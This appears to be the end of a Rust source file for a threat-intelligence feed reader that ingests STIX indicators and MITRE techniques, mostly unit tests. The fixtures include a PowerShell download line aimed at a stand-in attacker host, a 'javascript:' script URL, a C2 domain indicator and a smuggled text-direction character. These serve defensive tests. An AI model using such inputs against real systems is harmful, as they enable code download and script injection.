                "the whole file".into()
            } else {
                l.found.found
            },
            feed: l.found.feed,
            at: When(l.found_at),
        })
        .collect();
    ThreatsTemplate {
        shell: web::Shell::load(&state, org, &session, "threats").await?,
        feeds,
        late,
        late_count,
        withdrawn,
        can_allow: session.principal.allows(Action::ManageIdentity),
    }
    .render()
    .map(Html)
    .map_err(|_| WebError(StatusCode::INTERNAL_SERVER_ERROR))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;
    fn config() -> Config {
        Config {
            org: Uuid::nil(),
            name: "Example".into(),
            kind: FeedKind::Indicators,
            url: "https://taxii.example/api/collections/1/".into(),
            username: None,
            secret_url: None,
            client_id: None,
            secret_file: None,
            tls_ca_file: None,
            every_minutes: 60,
            on_match: OnMatch::Block,
            min_confidence: 0,
            ignore: vec![],
        }
    }
    #[test]
    fn only_a_safe_address_is_accepted() {
        assert!(build(&[config()]).is_ok());
        for url in [
            "http://taxii.example/api/collections/1/",
            "https://user:pass@taxii.example/api/collections/1/",
            "https://taxii.example/taxii2/",
            "https://taxii.example/api/collections/",
            "https://taxii.example/api/collections/1/extra/",
            "https://taxii.example/api/collections/1/?a=b",
        ] {
            let bad = Config {
                url: url.into(),
                ..config()
            };
            assert!(build(&[bad]).is_err(), "{url}");
        }
        for bad_user in ["", "a:b", "user\nname"] {
            let bad = Config {
                username: Some(bad_user.into()),
                ..config()
            };
            assert!(
                Feed::new(
                    &bad,
                    Some(Secret::File(zeroize::Zeroizing::new("secret".into())))
                )
                .is_err(),
                "{bad_user:?}"
            );
        }
        let half = Config {
            username: Some("agency".into()),
            ..config()
        };
        assert!(build(&[half]).is_err());
        assert!(build(&[config(), config()]).is_err());
    }
    #[test]
    fn a_page_keeps_what_it_can_use_and_forgets_what_was_withdrawn() {
        let page = read(
            &[
                json!({"type":"indicator","id":"indicator--1","pattern_type":"stix","pattern":"[domain-name:value = 'evil.example']","name":"Loader\u{202e} C2","valid_until":"2030-01-01T00:00:00Z","confidence":80}),
                json!({"type":"indicator","id":"indicator--2","pattern":"[domain-name:value = 'old.example']","revoked":true}),
                json!({"type":"indicator","id":"indicator--3","pattern_type":"yara","pattern":"rule x {}"}),
                json!({"type":"indicator","id":"indicator--4","pattern":"[domain-name:value = 'maybe.example']","confidence":10}),
                json!({"type":"malware","id":"malware--1","name":"x"}),
                json!("nonsense"),
            ],
            50,
        );
        assert_eq!(page.seen.len(), 4);
        assert_eq!((page.keep.len(), page.unused), (1, 2));
        assert_eq!(page.keep[0].value, "evil.example");
        assert!(!page.keep[0].name.contains('\u{202e}'));
        assert_eq!(page.keep[0].valid_until, Some(1_893_456_000));
    }
    #[test]
    fn techniques_are_read_the_way_mitre_writes_them() {
        let technique = |id: &str, extra: Value| {
            let mut o = json!({"type":"attack-pattern","id":format!("attack-pattern--{id}"),"name":"PowerShell",
                "external_references":[{"source_name":"other","external_id":"X"},{"source_name":"mitre-attack","external_id":id,"url":"javascript:alert(1)"}],
                "kill_chain_phases":[{"kill_chain_name":"mitre-attack","phase_name":"defense-impairment"}]});
            for (k, v) in extra.as_object().unwrap() {
                o[k] = v.clone();
            }
            o
        };
        let page = read_techniques(&[
            technique("T1059.001", json!({})),
            technique("T1562.001", json!({"revoked":true})),
            technique("T1000", json!({"x_mitre_deprecated":true})),
            technique("TA0002", json!({})),
            json!({"type":"indicator","id":"indicator--1"}),
        ]);
        assert_eq!(
            (page.seen.len(), page.techniques.len(), page.unused),
            (4, 1, 1)
        );
        assert_eq!(page.techniques[0].technique, "T1059.001");
        assert_eq!(page.techniques[0].tactics, ["defense impairment"]);
        for bad in [
            "T105",
            "T1059.1",
            "T1059.001/..",
            "1059",
            "T\u{661}\u{662}\u{663}\u{664}",
        ] {
            assert!(!technique_id(bad), "{bad}");
        }
    }
    #[test]
    fn a_name_you_rely_on_can_be_ignored() {
        let feed = build(&[Config {
            ignore: vec!["github.com".into()],
            ..config()
        }])
        .unwrap();
        let found = |found: &str| Match {
            feed: "Example".into(),
            indicator: "indicator--1".into(),
            name: String::new(),
            kind: Kind::Domain,
            listed: found.into(),
            found: found.into(),
            line: None,
        };
        assert!(feed[0].ignores(&found("github.com")));
        assert!(feed[0].ignores(&found("api.github.com")));
        assert!(feed[0].ignores(&found("https://github.com/x")));
        assert!(feed[0].ignores(&found("https://api.github.com/x")));
        assert!(!feed[0].ignores(&found("notgithub.com")));
        assert!(!feed[0].ignores(&found("https://notgithub.com/x")));
        let v6 = build(&[Config {
            ignore: vec!["2001:db8::1".into()],
            ..config()
        }])
        .unwrap();
        assert!(v6[0].ignores(&found("https://[2001:db8::1]/a")));
    }
    #[test]
    fn numbers_and_times_read_naturally() {
        assert_eq!(
            (
                thousands(7),
                thousands(48_213),
                thousands(-100),
                thousands(-1_234)
            ),
            ("7".into(), "48,213".into(), "-100".into(), "-1,234".into())
        );
    }
    #[test]
    fn a_script_is_known_by_all_three_fingerprints() {
        let (all, _) = read_file("a.ps1", b"iwr https://evil.example/x");
        let kinds: Vec<_> = all.iter().map(|o| o.kind).collect();
        for kind in [Kind::Sha256, Kind::Sha1, Kind::Md5, Kind::Domain, Kind::Url] {
            assert!(kinds.contains(&kind));
        }
    }
}
